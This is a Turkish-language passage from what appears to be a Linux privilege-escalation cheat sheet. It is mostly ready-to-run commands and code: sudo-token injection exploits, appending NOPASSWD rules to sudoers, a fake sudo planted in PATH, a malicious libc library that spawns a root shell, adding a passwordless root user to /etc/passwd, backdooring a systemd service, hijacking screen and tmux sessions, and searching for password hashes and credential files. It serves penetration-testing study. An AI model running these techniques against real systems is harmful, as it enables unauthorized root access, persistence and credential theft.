`sudo -l` komutuna erişiminiz varsa, herhangi bir sudo kuralının nasıl istismar edilebileceğini bulup bulmadığını denetlemek için [**FallOfSudo**](https://github.com/CyberOne-Security/FallofSudo) aracını kullanabilirsiniz.

### <span class="translation-source-anchor" id="reusing-sudo-tokens"></span>Sudo Belirteçlerini Yeniden Kullanma

**sudo erişiminiz** olduğu ancak parolayı bilmediğiniz durumlarda, **bir sudo komutunun çalıştırılmasını bekleyip ardından oturum belirtecini ele geçirerek** ayrıcalıklarınızı yükseltebilirsiniz.<sup>[[18]](#references)</sup>

Ayrıcalıkları yükseltme gereksinimleri:

- Zaten "_sampleuser_" kullanıcısı olarak bir kabuğunuz var
- "_sampleuser_" son **15 dakika içinde** bir şeyi çalıştırmak için **`sudo` kullanmış** (varsayılan olarak bu, herhangi bir parola girmeden `sudo` kullanmamızı sağlayan sudo belirtecinin geçerlilik süresidir)
- `cat /proc/sys/kernel/yama/ptrace_scope` çıktısı 0
- `gdb` erişilebilir durumda (yükleyebilirsiniz)

(`ptrace_scope` değerini geçici olarak `echo 0 | sudo tee /proc/sys/kernel/yama/ptrace_scope` ile etkinleştirebilir veya `/etc/sysctl.d/10-ptrace.conf` dosyasını kalıcı olarak değiştirip `kernel.yama.ptrace_scope = 0` değerini ayarlayabilirsiniz)

Tüm bu gereksinimler karşılanıyorsa, **şu yöntemi kullanarak ayrıcalıkları yükseltebilirsiniz:** [**https://github.com/nongiach/sudo_inject**](https://github.com/nongiach/sudo_inject)

- **İlk istismar** (`exploit.sh`), _/tmp_ içinde `activate_sudo_token` ikilisini oluşturur. Bu ikiliyi **oturumunuzda sudo belirtecini etkinleştirmek** için kullanabilirsiniz (otomatik olarak root kabuğu açılmaz; `sudo su` komutunu çalıştırın):

```bash
bash exploit.sh
/tmp/activate_sudo_token
sudo su
```

- **İkinci istismar** (`exploit_v2.sh`), _/tmp_ içinde **root'a ait ve setuid biti ayarlanmış** bir sh kabuğu oluşturur

```bash
bash exploit_v2.sh
/tmp/sh -p
```

- **Üçüncü istismar** (`exploit_v3.sh`), **sudoers dosyası oluşturur** ; bu dosya **sudo belirteçlerini kalıcı hâle getirir ve tüm kullanıcıların sudo kullanmasına izin verir**

```bash
bash exploit_v3.sh
sudo su
```

### <span class="translation-source-anchor" id="varrunsudotsusername"></span>/var/run/sudo/ts/\<Kullanıcı adı>

Klasörde veya klasör içindeki oluşturulmuş dosyalardan herhangi birinde **yazma izniniz** varsa, [**write_sudo_token**](https://github.com/nongiach/sudo_inject/tree/master/extra_tools) ikilisini kullanarak **bir kullanıcı ve PID için sudo belirteci oluşturabilirsiniz**.\
Örneğin, _/var/run/sudo/ts/sampleuser_ dosyasının üzerine yazabiliyorsanız ve bu kullanıcı olarak PID'si 1234 olan bir kabuğunuz varsa, parolayı bilmenize gerek kalmadan şu komutla **sudo ayrıcalıkları edinebilirsiniz** :

```bash
./write_sudo_token 1234 > /var/run/sudo/ts/sampleuser
```

### /etc/sudoers, /etc/sudoers.d

`/etc/sudoers` dosyası ve `/etc/sudoers.d` içindeki dosyalar, kimlerin `sudo` kullanabileceğini ve nasıl kullanabileceğini yapılandırır. Bu dosyalar **varsayılan olarak yalnızca root kullanıcısı ve root grubu tarafından okunabilir**.\
**Bu** dosyayı **okuyabiliyorsanız** **ilginç bilgilere ulaşabilirsiniz**; herhangi bir dosyaya **yazabiliyorsanız** **ayrıcalıkları yükseltebilirsiniz**.

```bash
ls -l /etc/sudoers /etc/sudoers.d/
ls -ld /etc/sudoers.d/
```

Yazma izniniz varsa bu izni kötüye kullanabilirsiniz

```bash
echo "$(whoami) ALL=(ALL) NOPASSWD: ALL" >> /etc/sudoers
echo "$(whoami) ALL=(ALL) NOPASSWD: ALL" >> /etc/sudoers.d/README
```

Bu izinleri kötüye kullanmanın başka bir yolu:

```bash
# makes it so every terminal can sudo
echo "Defaults !tty_tickets" > /etc/sudoers.d/win
# makes it so sudo never times out
echo "Defaults timestamp_timeout=-1" >> /etc/sudoers.d/win
```

### DOAS

`sudo` ikilisinin OpenBSD için `doas` gibi bazı alternatifleri vardır; yapılandırmasını `/etc/doas.conf` konumunda kontrol etmeyi unutmayın

```bash
permit nopass demo as root cmd vim
permit nopass demo as root cmd python3
permit nopass keepenv demo as root cmd /opt/backup.sh
```

`doas` bir düzenleyiciye veya yorumlayıcıya izin veriyorsa GTFOBins tarzı kaçış yöntemlerini kontrol edin:

```bash
doas vim
:!/bin/sh
```

Orijinal Python tabanlı `dstat` için root yetkileri sağlayan bir `doas` kuralında eklenti yolunu da incelemek gerekir. [Kılavuzu](https://github.com/dstat-real/dstat/blob/master/docs/dstat.1) ve [kaynak kodu](https://github.com/dstat-real/dstat/blob/master/dstat), `dstat_*.py` eklentileri için konumlar arasında `/usr/share/dstat/` ve `/usr/local/share/dstat/` dizinlerini listeler. Mevcut kullanıcı, kurulu derlemenin gerçekten kullandığı bir konuma yazma ve arama iznine sahipse, seçilen bir eklenti `doas` RunAs kimliğiyle çalışabilir. Etkin kuralı, ilgili derlemedeki eklenti aramasını, dizin ve üst dizin izinlerini veya ACL'leri ve çağıranın eklenti seçip seçemediğini doğrulayın; yalnızca bir `dstat` kuralı ya da yazılabilir dizin, araştırma için bir ipucundan ibarettir. Diğer `dstat` uygulamaları farklı eklenti sistemleri kullanabilir. Bir eklentiyi yüklemeden meta verileri pasif olarak inceleyin.

### <span class="translation-source-anchor" id="sudo-hijacking"></span>Sudo'yu Ele Geçirme

Bir **kullanıcının genellikle bir makineye bağlanıp yetkilerini yükseltmek için `sudo` kullandığını** biliyorsanız ve bu kullanıcının bağlamında bir kabuk elde ettiyseniz, kodunuzu root olarak ve ardından kullanıcının komutunu çalıştıracak **yeni bir sudo yürütülebilir dosyası oluşturabilirsiniz** . Ardından, kullanıcı sudo çalıştırdığında sizin sudo yürütülebilir dosyanız çalışsın diye, kullanıcı bağlamındaki **$PATH'i değiştirin** (örneğin, .bash_profile dosyasına yeni yolu ekleyerek).

Kullanıcı farklı bir kabuk (bash dışında) kullanıyorsa yeni yolu eklemek için başka dosyaları değiştirmeniz gerekeceğini unutmayın. Örneğin[ sudo-piggyback](https://github.com/APTy/sudo-piggyback), `~/.bashrc`, `~/.zshrc` ve `~/.bash_profile` dosyalarını değiştirir. Başka bir örneği [bashdoor.py](https://github.com/n00py/pOSt-eX/blob/master/empire_modules/bashdoor.py) içinde bulabilirsiniz.

Ya da şuna benzer bir şey çalıştırabilirsiniz:

```bash
cat >/tmp/sudo <<EOF
#!/bin/bash
/usr/bin/sudo whoami > /tmp/privesc
/usr/bin/sudo "\$@"
EOF
chmod +x /tmp/sudo
echo ‘export PATH=/tmp:$PATH’ >> $HOME/.zshenv # or ".bashrc" or any other

# From the victim
zsh
echo $PATH
sudo ls
```

## <span class="translation-source-anchor" id="shared-library"></span>Paylaşılan Kitaplık

### ld.so

`/etc/ld.so.conf` dosyası, **yüklenen yapılandırma dosyalarının nerede bulunduğunu** belirtir. Genellikle bu dosyada şu yol yer alır: `include /etc/ld.so.conf.d/*.conf`

Bu, `/etc/ld.so.conf.d/*.conf` konumundaki yapılandırma dosyalarının okunacağı anlamına gelir. Bu yapılandırma dosyaları, **kitaplıkların** **aranacağı** **diğer klasörleri** gösterir. Örneğin, `/etc/ld.so.conf.d/libc.conf` dosyasının içeriği `/usr/local/lib` şeklindedir. **Bu, sistemin kitaplıkları `/usr/local/lib` içinde arayacağı anlamına gelir**.

Herhangi bir nedenle **bir kullanıcının** belirtilen konumlardan herhangi birinde yazma izni varsa: `/etc/ld.so.conf`, `/etc/ld.so.conf.d/`, `/etc/ld.so.conf.d/` içindeki herhangi bir dosya ya da `/etc/ld.so.conf.d/*.conf` içindeki yapılandırma dosyasında belirtilen herhangi bir klasör, bu kullanıcı yetkilerini yükseltebilir.\
Aşağıdaki sayfada **bu yanlış yapılandırmanın nasıl istismar edileceğine** göz atın:


{{#ref}}
../../interesting-files-permissions/ld.so.conf-example.md
{{#endref}}

### RPATH

```
level15@nebula:/home/flag15$ readelf -d flag15 | egrep "NEEDED|RPATH"
 0x00000001 (NEEDED)                     Shared library: [libc.so.6]
 0x0000000f (RPATH)                      Library rpath: [/var/tmp/flag15]

level15@nebula:/home/flag15$ ldd ./flag15
 linux-gate.so.1 =>  (0x0068c000)
 libc.so.6 => /lib/i386-linux-gnu/libc.so.6 (0x00110000)
 /lib/ld-linux.so.2 (0x005bb000)
```

Kitaplık `/var/tmp/flag15/` konumuna kopyalandığında, `RPATH` değişkeninde belirtildiği gibi program tarafından bu konumda kullanılacaktır.

```
level15@nebula:/home/flag15$ cp /lib/i386-linux-gnu/libc.so.6 /var/tmp/flag15/

level15@nebula:/home/flag15$ ldd ./flag15
 linux-gate.so.1 =>  (0x005b0000)
 libc.so.6 => /var/tmp/flag15/libc.so.6 (0x00110000)
 /lib/ld-linux.so.2 (0x00737000)
```

Ardından `/var/tmp` içinde `gcc -fPIC -shared -static-libgcc -Wl,--version-script=version,-Bstatic exploit.c -o libc.so.6` ile kötü amaçlı bir kitaplık oluşturun.

```c
#include<stdlib.h>
#define SHELL "/bin/sh"

int __libc_start_main(int (*main) (int, char **, char **), int argc, char ** ubp_av, void (*init) (void), void (*fini) (void), void (*rtld_fini) (void), void (* stack_end))
{
 char *file = SHELL;
 char *argv[] = {SHELL,0};
 setresuid(geteuid(),geteuid(), geteuid());
 execve(file,argv,0);
}
```

## <span class="translation-source-anchor" id="capabilities"></span>Yetenekler

Linux yetenekleri, **bir sürece kullanılabilir root ayrıcalıklarının bir alt kümesini** sağlar. Bu, root **ayrıcalıklarını daha küçük ve birbirinden farklı birimlere** etkili biçimde ayırır. Bu birimlerin her biri daha sonra süreçlere bağımsız olarak verilebilir. Bu sayede ayrıcalıkların tümü azaltılır ve istismar riskleri düşürülür.\
Yetenekler ve bunların nasıl kötüye kullanılacağı hakkında **daha fazla bilgi edinmek** için şu sayfayı okuyun:


{{#ref}}
../../interesting-files-permissions/linux-capabilities.md
{{#endref}}

## <span class="translation-source-anchor" id="directory-permissions"></span>Dizin izinleri

Bir dizinde **"yürütme" biti** , etkilenen kullanıcının klasöre "**cd**" komutuyla girebileceği anlamına gelir.\
**"Okuma"** biti, kullanıcının **dosyaları** **listeleyebileceği**, **"yazma"** biti ise kullanıcının yeni **dosyalar** **silip** **oluşturabileceği** anlamına gelir.

## <span class="translation-source-anchor" id="acls"></span>ACL'ler

Erişim Kontrol Listeleri (ACL'ler), **geleneksel ugo/rwx izinlerini geçersiz kılabilen** ikinci bir isteğe bağlı izin katmanıdır. Bu izinler, sahip olmayan veya grubun parçası olmayan belirli kullanıcılara haklar vererek ya da bu hakları reddederek dosya veya dizin erişimi üzerindeki denetimi artırır. Bu düzeydeki **ayrıntı düzeyi, erişimin daha hassas biçimde yönetilmesini sağlar**. Daha fazla ayrıntıyı [**burada**](https://linuxconfig.org/how-to-manage-acls-on-linux) bulabilirsiniz.<sup>[[19]](#references)</sup>

Bir kullanıcıya "kali" adlı dosya üzerinde okuma ve yazma izinleri **verin** :

```bash
setfacl -m u:kali:rw file.txt
#Set it in /etc/sudoers or /etc/sudoers.d/README (if the dir is included)

setfacl -b file.txt #Remove the ACL of the file
```

Sistemdeki belirli ACL'lere sahip dosyaları **getirin** :

```bash
getfacl -t -s -R -p /bin /etc /home /opt /root /sbin /usr /tmp 2>/dev/null
```

### <span class="translation-source-anchor" id="hidden-acl-backdoor-on-sudoers-drop-ins"></span>sudoers ek dosyalarında gizli ACL arka kapısı

Yaygın bir yanlış yapılandırma, `/etc/sudoers.d/` konumunda `440` moduna sahip, root'un sahibi olduğu bir dosyanın ACL aracılığıyla düşük ayrıcalıklı bir kullanıcıya yazma erişimi vermeye devam etmesidir.

```bash
ls -l /etc/sudoers.d/*
getfacl /etc/sudoers.d/<file>
```

`user:alice:rw-` gibi bir şey görürseniz, kullanıcı kısıtlayıcı mod bitlerine rağmen bir sudo kuralı ekleyebilir:

```bash
echo 'alice ALL=(ALL) NOPASSWD:ALL' >> /etc/sudoers.d/<file>
visudo -cf /etc/sudoers.d/<file>
sudo -l
```

Bu, etkisi yüksek bir ACL kalıcılık/ayrıcalık yükseltme yoludur; çünkü yalnızca `ls -l` incelemesi yapıldığında kolayca gözden kaçabilir.

## <span class="translation-source-anchor" id="open-shell-sessions"></span>Açık kabuk oturumları

Kullanıcılar arası GNU Screen erişimi yalnızca sürüme değil, **çalışan oturumun yapılandırmasına ve ACL'sine** bağlıdır. [GNU Screen belgelerinde](https://www.gnu.org/software/screen/manual/html_node/Multiuser-Session.html), çok kullanıcılı desteğiyle derlenmiş olması gerektiği açıklanır; `multiuser on` ve `acladd` ya da uygun bir `aclchg` izni, başka bir kullanıcının oturuma bağlanmasına olanak tanır. Oturumlar arası kullanıcı araması için [kılavuzda setuid-root da gerekli görülür](https://www.gnu.org/software/screen/manual/html_node/Invoking-Screen.html). Görünür, root sahipliğindeki bir soket veya SUID `screen` ikilisi tek başına bağlanılabilir bir root kabuğunun varlığını kanıtlamaz. Bunu ayrıcalık yükseltme olarak değerlendirmeden önce etkin oturumun çok kullanıcılı olduğunu, mevcut kullanıcının etkili girdi/komut izinlerine sahip bulunduğunu ve oturumdaki kabuğun ayrıcalıklı sahibin kimliğiyle çalıştığını doğrulayın.

### <span class="translation-source-anchor" id="screen-sessions-hijacking"></span>screen oturumlarının ele geçirilmesi

**screen oturumlarını listele**

```bash
screen -ls
screen -ls <username>/ # Show another user' screen sessions

# Socket locations (some systems expose one as symlink of the other)
ls /run/screen/ /var/run/screen/ 2>/dev/null
```

![screen oturumlarının ele geçirilmesi - Soket konumları (bazı sistemlerde biri diğerinin sembolik bağlantısı olarak sunulur): ls /run/screen/ /var/run/screen/ 2 /dev/null](<../../images/image (141).png>)

**Bir oturuma bağlan**

```bash
screen -dr <session> #The -d is to detach whoever is attached to it
screen -dr 3350.foo #In the example of the image
screen -x [user]/[session id]
```

## <span class="translation-source-anchor" id="tmux-sessions-hijacking"></span>tmux oturumlarının ele geçirilmesi

Bu, **eski tmux sürümlerinde** bir sorundu. Ayrıcalıksız bir kullanıcı olarak root tarafından oluşturulmuş bir tmux (v2.1) oturumunu ele geçiremedim.

**tmux oturumlarını listele**

```bash
tmux ls
ps aux | grep tmux #Search for tmux consoles not using default folder for sockets
tmux -S /tmp/dev_sess ls #List using that socket, you can start a tmux session in that socket with: tmux -S /tmp/dev_sess
```

![Soket konumları (bazı sistemlerde biri diğerinin sembolik bağlantısı olarak sunulur) - tmux oturumlarının ele geçirilmesi: tmux -S /tmp/dev sess ls Bu soketi kullanarak listeleme; bu sokette bir tmux oturumu başlatabilirsin...](<../../images/image (837).png>)

**Bir oturuma bağlan**

```bash
tmux attach -t myname #If you write something in this session it will appears in the other opened one
tmux attach -d -t myname #First detach the session from the other console and then access it yourself

ls -la /tmp/dev_sess #Check who can access it
rw-rw---- 1 root devs 0 Sep  1 06:27 /tmp/dev_sess #In this case root and devs can
# If you are root or devs you can access it
tmux -S /tmp/dev_sess attach -t 0 #Attach using a non-default tmux socket
```

Bir örnek için **HTB'deki Valentine kutusuna** göz atın.

## SSH

### <span class="translation-source-anchor" id="debian-openssl-predictable-prng---cve-2008-0166"></span>Debian OpenSSL Öngörülebilir PRNG - CVE-2008-0166

Etkilenen Debian veya türevi OpenSSL derlemeleriyle geçmişteki güvenlik açığı döneminde oluşturulan anahtarların rastgeleliği öngörülebilir olabilir; ana makinenin mevcut dağıtımı veya yamalı OpenSSL sürümü, eski bir anahtarın nasıl oluşturulduğunu göstermez. **Belirli anahtarı** uygun bir tarihsel kara liste ve kaynağı açısından kontrol edin. Debian'ın [`ssh-vulnkey` kılavuzu](https://manpages.debian.org/wheezy/openssh-client/ssh-vulnkey.1.en.html) ortak anahtarların ve `authorized_keys` dosyalarının kontrol edilmesini açıklar; [DSA-1571-1](https://security-tracker.debian.org/tracker/DSA-1571-1) ise OpenSSL düzeltmesini kayda geçirir. Ayrıcalıklı bir hesabın `authorized_keys` dosyasındaki bir kayıt, yalnızca eşleşen özel anahtar kurtarılabiliyorsa ve etkin SSH ilkesi bu hesabın söz konusu anahtarı kullanmasına hâlâ izin veriyorsa bir yetki yükseltme fırsatıdır; zayıf bir **ana makine** anahtarı tek başına oturum açma kimlik bilgisi değildir. Güvenliği ihlal edilmiş anahtarları değiştirin ve bunlara ait eski yetkilendirmeleri kaldırın.

### <span class="translation-source-anchor" id="ssh-interesting-configuration-values"></span>İlgi çekici SSH yapılandırma değerleri

- **PasswordAuthentication:** Parola kimlik doğrulamasına izin verilip verilmediğini belirtir. OpenSSH'nin upstream varsayılanı `yes` değeridir; dağıtım yapılandırması bunu geçersiz kılabilir.
- **PubkeyAuthentication:** Açık anahtar kimlik doğrulamasına izin verilip verilmediğini belirtir. Varsayılan değer `yes` şeklindedir.
- **PermitEmptyPasswords**: Parola kimlik doğrulamasına izin verildiğinde, sunucunun boş parola dizelerine sahip hesaplarla oturum açılmasına izin verip vermediğini belirtir. Varsayılan değer `no` şeklindedir.

### <span class="translation-source-anchor" id="login-control-files"></span>Oturum açma denetim dosyaları

Bu dosyalar kimlerin nasıl oturum açabileceğini etkiler:

- **`/etc/nologin`**: varsa, root dışındaki kullanıcıların oturum açmasını engeller ve içindeki mesajı gösterir.
- **`/etc/securetty`**: root kullanıcısının nereden oturum açabileceğini kısıtlar (TTY izin listesi).
- **`/etc/motd`**: oturum açıldıktan sonra gösterilen başlık (ortam veya bakım ayrıntılarını açığa çıkarabilir).

### PermitRootLogin

Root kullanıcısının ssh kullanarak oturum açıp açamayacağını belirtir. OpenSSH'nin üst kaynak kodundaki varsayılanı `prohibit-password` değeridir; dağıtım yapılandırması bunu geçersiz kılabilir. Olası değerler:

- `yes`: root, parola ve özel anahtar kullanarak oturum açabilir
- `without-password` veya `prohibit-password`: root yalnızca özel anahtarla oturum açabilir
- `forced-commands-only`: Root yalnızca özel anahtar kullanarak ve komut seçenekleri belirtilmişse oturum açabilir
- `no` : no

### <span class="translation-source-anchor" id="trusted-ssh-user-certificate-authorities"></span>Güvenilen SSH kullanıcı sertifikası yetkilileri

`TrustedUserCAKeys`, sshd'nin **kullanıcı** sertifikalarını imzalamak için güvendiği ortak anahtarları belirtir. Karşılık gelen özel CA anahtarı daha düşük ayrıcalıklı bir kullanıcı tarafından okunabiliyorsa, kimin sertifika alabileceğini ve hangi hesap sorumlularının kimliğini doğrulamak için kullanılabileceğini inceleyin. `AuthorizedPrincipalsFile` veya `AuthorizedPrincipalsCommand` kabul edilen adları kısıtlayabilir; ikisi de yapılandırılmamışsa sertifika hedef hesap adını içermelidir. `PermitRootLogin prohibit-password`, root kullanıcısının parolayla kimlik doğrulamasını engeller ancak sertifikayla kimlik doğrulamasına yine de izin verebilir. Bir anahtar yolunun açığa çıkmış olması tek başına erişimi kanıtlamaz: ortak/özel anahtar çiftini, etkin `Match` kurallarını, hesap ilkesini, anahtar parolasını, iptal durumunu ve kabul edilen imza algoritmalarını doğrulayın. Özel anahtar baytlarını numaralandırma çıktısına eklemeyin. [OpenSSH sunucu yapılandırma kılavuzuna](https://man.openbsd.org/sshd_config#TrustedUserCAKeys) bakın.

Ayrıcalık devri kuralı kullanıcının, anahtar sahibinin kimliği altında kısıtlamasız bir [`ssh-keygen -s` gibi sertifika imzalayıcıyı](https://man.openbsd.org/ssh-keygen#-s) çağırmasına izin veriyorsa, özel bir CA anahtarı mevcut kullanıcı tarafından **okunamasa bile kullanılabilir** . İzin verilen tam komut ve bağımsız değişkenleri; imzalayan hesabın anahtara erişimi, etkin sshd yapılandırmasının güvendiği ortak CA, hedef hesap için kabul edilen sorumlu, sertifikanın geçerliliği ve o hesabın oturum açma ilkesiyle karşılaştırın. Yetki devredilmiş bir imzalayıcı komutu veya güvenilen bir CA dosyası tek başına başka bir hesaba erişimi kanıtlamaz; pasif numaralandırma sırasında deneme sertifikası imzalamayın.

Ayrı, hesap başına CA güven yolu için [SSH sertifikası sorumlu ayıracı karışıklığı](../../../network-services-pentesting/pentesting-ssh.md#ssh-certificate-principal-delimiter-confusion) konusuna bakın.

### AuthorizedKeysFile

Kullanıcı kimlik doğrulaması için kullanılabilecek ortak anahtarları içeren dosyaları belirtir. Ana dizinle değiştirilecek `%h` gibi belirteçler içerebilir. **Mutlak yollar** (`/` ile başlayan) veya **kullanıcının ana dizinine göreli yollar** belirtebilirsiniz. Örneğin:

```bash
AuthorizedKeysFile    .ssh/authorized_keys access
```

Bu yapılandırma, "**testusername**" kullanıcısının **özel** anahtarıyla oturum açmaya çalıştığınızda ssh'nin anahtarınızın ortak anahtarını `/home/testusername/.ssh/authorized_keys` ve `/home/testusername/access` konumlarında bulunan anahtarlarla karşılaştıracağını belirtir.

### ForwardAgent/AllowAgentForwarding

SSH aracısı yönlendirme, anahtarları sunucunuzda bırakmak **yerine yerel SSH anahtarlarınızı kullanmanıza** olanak tanır (parola ifadeleri! olmadan). Böylece ssh üzerinden bir ana bilgisayara **atlayabilir** ve oradan **başka bir ana bilgisayara** **atlayabilirsiniz** **ilk ana bilgisayarınızda** bulunan **anahtarı** **kullanarak**.

Bu seçeneği `$HOME/.ssh.config` dosyasında şu şekilde ayarlamanız gerekir:

```
Host example.com
  ForwardAgent yes
```

Kullanıcı her farklı makineye geçtiğinde `Host` değeri `*` ise bu ana bilgisayarın anahtarlara erişebileceğini (bu bir güvenlik sorunudur) unutmayın.

`/etc/ssh_config` dosyası bu **seçenekleri** **geçersiz kılabilir** ve bu yapılandırmaya izin verebilir ya da vermeyebilir.\
`/etc/sshd_config` dosyasında `AllowAgentForwarding` anahtar sözcüğüyle ssh-agent yönlendirmesine **izin verilebilir** ya da **verilmeyebilir** (varsayılan olarak izin verilir).

Bir ortamda Agent Forwarding'in yapılandırıldığını fark ederseniz aşağıdaki sayfayı okuyun; çünkü **bu özelliği kötüye kullanarak ayrıcalıklarınızı yükseltebilirsiniz**:


{{#ref}}
../../user-information/ssh-forward-agent-exploitation.md
{{#endref}}

## <span class="translation-source-anchor" id="interesting-files"></span>İlginç Dosyalar

### <span class="translation-source-anchor" id="profiles-files"></span>Profil dosyaları

`/etc/profile` dosyası ve `/etc/profile.d/` altındaki dosyalar, **kullanıcı yeni bir kabuk başlattığında çalıştırılan betiklerdir**. Bu nedenle bunlardan herhangi birini **yazabilir veya değiştirebilirseniz ayrıcalıklarınızı yükseltebilirsiniz**.

```bash
ls -l /etc/profile /etc/profile.d/
```

Şüpheli bir profil betiği bulursanız **hassas bilgileri** kontrol edin.

### <span class="translation-source-anchor" id="passwdshadow-files"></span>Passwd/Shadow Dosyaları

İşletim sistemine bağlı olarak `/etc/passwd` ve `/etc/shadow` dosyaları farklı bir ad kullanıyor olabilir veya yedekleri bulunabilir. Bu nedenle, içlerinde **karma değerleri olup olmadığını** görmek için hepsini **bulmanız** ve **okuyup okuyamadığınızı kontrol etmeniz** önerilir:

```bash
#Passwd equivalent files
cat /etc/passwd /etc/pwd.db /etc/master.passwd /etc/group 2>/dev/null
#Shadow equivalent files
cat /etc/shadow /etc/shadow- /etc/shadow~ /etc/gshadow /etc/gshadow- /etc/master.passwd /etc/spwd.db /etc/security/opasswd 2>/dev/null
```

Bazı durumlarda `/etc/passwd` (veya eşdeğeri) dosyasında **parola karmaları** bulabilirsiniz.

```bash
grep -v '^[^:]*:[x\*]' /etc/passwd /etc/pwd.db /etc/master.passwd /etc/group 2>/dev/null
```

### <span class="translation-source-anchor" id="writable-etcpasswd"></span>Yazılabilir /etc/passwd

Önce aşağıdaki komutlardan biriyle bir parola oluşturun.

```
openssl passwd -1 -salt hacker hacker
mkpasswd -m SHA-512 hacker
python2 -c 'import crypt; print crypt.crypt("hacker", "$6$salt")'
```

Ardından `hacker` kullanıcısını ekleyin ve oluşturulan parolayı atayın.

```
hacker:GENERATED_PASSWORD_HERE:0:0:Hacker:/root:/bin/bash
```

Örneğin: `hacker:$1$hacker$TzyKlv0/R/c28R.GAeLw.1:0:0:Hacker:/root:/bin/bash`

Artık `hacker:hacker` bilgileriyle `su` komutunu kullanabilirsiniz.

Alternatif olarak, parola gerektirmeyen sahte bir kullanıcı eklemek için aşağıdaki satırları kullanabilirsiniz.\
UYARI: makinenin mevcut güvenlik düzeyini düşürebilirsiniz.

```
echo 'dummy::0:0::/root:/bin/bash' >>/etc/passwd
su - dummy
```

NOT: BSD platformlarında `/etc/passwd`, `/etc/pwd.db` ve `/etc/master.passwd` konumlarında bulunur; ayrıca `/etc/shadow` dosyasının adı `/etc/spwd.db` olarak değiştirilmiştir.

Bazı **hassas dosyalara yazıp yazamadığınızı** kontrol etmelisiniz. Örneğin, herhangi bir **hizmet yapılandırma dosyasına** yazabiliyor musunuz?

```bash
find / '(' -type f -or -type d ')' '(' '(' -user $USER ')' -or '(' -perm -o=w ')' ')' 2>/dev/null | grep -v '/proc/' | grep -v $HOME | sort | uniq #Find files owned by the user or writable by anybody
for g in `groups`; do find \( -type f -or -type d \) -group $g -perm -g=w 2>/dev/null | grep -v '/proc/' | grep -v $HOME; done #Find files writable by any group of the user
```

Örneğin, makinede bir **tomcat** sunucusu çalışıyorsa ve **/etc/systemd/ içindeki Tomcat hizmet yapılandırma dosyasını değiştirebiliyorsanız,** şu satırları değiştirebilirsiniz:

```
ExecStart=/path/to/backdoor
User=root
Group=root
```

Arka kapınız, tomcat bir sonraki başlatıldığında çalıştırılır.

### <span class="translation-source-anchor" id="check-folders"></span>Klasörleri Kontrol Edin

Aşağıdaki klasörlerde yedekler veya ilginç bilgiler bulunabilir: **/tmp**, **/var/tmp**, **/var/backups, /var/mail, /var/spool/mail, /etc/exports, /root** (Son klasörü muhtemelen okuyamazsınız ama yine de deneyin.)

```bash
ls -a /tmp /var/tmp /var/backups /var/mail/ /var/spool/mail/ /root
```

### <span class="translation-source-anchor" id="weird-locationowned-files"></span>Şüpheli Konumlar/Sahipli Dosyalar

```bash
#root owned files in /home folders
find /home -user root 2>/dev/null
#Files owned by other users in folders owned by me
for d in `find /var /etc /home /root /tmp /usr /opt /boot /sys -type d -user $(whoami) 2>/dev/null`; do find $d ! -user `whoami` -exec ls -l {} \; 2>/dev/null; done
#Files owned by root, readable by me but not world readable
find / -type f -user root ! -perm -o=r 2>/dev/null
#Files owned by me or world writable
find / '(' -type f -or -type d ')' '(' '(' -user $USER ')' -or '(' -perm -o=w ')' ')' ! -path "/proc/*" ! -path "/sys/*" ! -path "$HOME/*" 2>/dev/null
#Writable files by each group I belong to
for g in `groups`;
      do printf "  Group $g:\n";
      find / '(' -type f -or -type d ')' -group $g -perm -g=w ! -path "/proc/*" ! -path "/sys/*" ! -path "$HOME/*" 2>/dev/null
      done
done
```

### <span class="translation-source-anchor" id="modified-files-in-last-mins"></span>Son dakikalarda değiştirilen dosyalar

```bash
find / -type f -mmin -5 ! -path "/proc/*" ! -path "/sys/*" ! -path "/run/*" ! -path "/dev/*" ! -path "/var/lib/*" 2>/dev/null
```

### <span class="translation-source-anchor" id="sqlite-db-files"></span>SQLite veritabanı dosyaları

```bash
find / -name '*.db' -o -name '*.sqlite' -o -name '*.sqlite3' 2>/dev/null
```

Okunabilir uygulama veritabanlarında kullanıcı adları ve parola karmaları için tablo ve sütun adlarını inceleyin. Bir karma bulmak, parolasını kurtarmak ve yerel bir hesapta yeniden kullanıldığını kanıtlamak ayrı adımlardır; 32 karakterlik genel bir onaltılık dizge MD5 ya da hesap erişimi olduğu sonucuna varmak için yeterli değildir.

### <span class="translation-source-anchor" id="_history-sudo_as_admin_successful-profile-bashrc-httpdconf-plan-htpasswd-git-credentials-rhosts-hostsequiv-dockerfile-docker-composeyml-files"></span>\*\_history, .sudo_as_admin_successful, profile, bashrc, httpd.conf, .plan, .htpasswd, .git-credentials, .rhosts, hosts.equiv, Dockerfile, docker-compose.yml dosyaları

```bash
find / -type f \( -name "*_history" -o -name ".sudo_as_admin_successful" -o -name ".profile" -o -name "*bashrc" -o -name "httpd.conf" -o -name "*.plan" -o -name ".htpasswd" -o -name ".git-credentials" -o -name "*.rhosts" -o -name "hosts.equiv" -o -name "Dockerfile" -o -name "docker-compose.yml" \) 2>/dev/null
```

Okunabilir bir kabuk geçmişinde `sudo` komutunun ardından kısa, parolaya benzeyen bir satır varsa, çevresindeki satırları elle inceleyin. Normal `sudo` istemine girilen parola kabuk geçmişine kaydedilmez; sonraki satır yalnızca kabuğa yanlışlıkla girilmiş olabilecek bir metindir, geçerli bir parolanın kanıtı değildir. `.sudo_as_admin_successful` işaretçisi önceki kullanımı kaydeder, mevcut yetkilendirmeyi değil.

### <span class="translation-source-anchor" id="hidden-files"></span>Gizli dosyalar

```bash
find / -type f -iname ".*" -ls 2>/dev/null
```

### <span class="translation-source-anchor" id="scriptbinaries-in-path"></span>**PATH içindeki betikler/ikili dosyalar**

```bash
for d in `echo $PATH | tr ":" "\n"`; do find $d -name "*.sh" 2>/dev/null; done
for d in `echo $PATH | tr ":" "\n"`; do find $d -type f -executable 2>/dev/null; done
```

### <span class="translation-source-anchor" id="web-files"></span>**Web dosyaları**

```bash
ls -alhR /var/www/ 2>/dev/null
ls -alhR /srv/www/htdocs/ 2>/dev/null
ls -alhR /usr/local/www/apache22/data/
ls -alhR /opt/lampp/htdocs/ 2>/dev/null
```

### <span class="translation-source-anchor" id="backups"></span>**Yedekler**

